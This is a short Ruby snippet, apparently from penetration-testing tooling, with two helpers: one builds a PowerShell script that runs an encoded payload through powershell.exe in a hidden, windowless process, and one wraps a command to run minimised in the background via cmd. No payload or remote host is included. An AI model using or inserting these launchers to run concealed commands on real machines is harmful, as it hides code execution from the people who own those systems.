# Builds a hidden PowerShell launcher string for testing.
def launcher(payload)
  <<~PS
    $s=New-Object System.Diagnostics.ProcessStartInfo
    $s.FileName='powershell.exe'
    $s.Arguments='-EncodedCommand #{payload}'
    $s.UseShellExecute=$false
    $s.WindowStyle='Hidden'
    $s.CreateNoWindow=$true
    $p=[System.Diagnostics.Process]::Start($s)
  PS
end
def detached(cmd)
  "%COMSPEC% /b /c start /b /min #{cmd}"
end
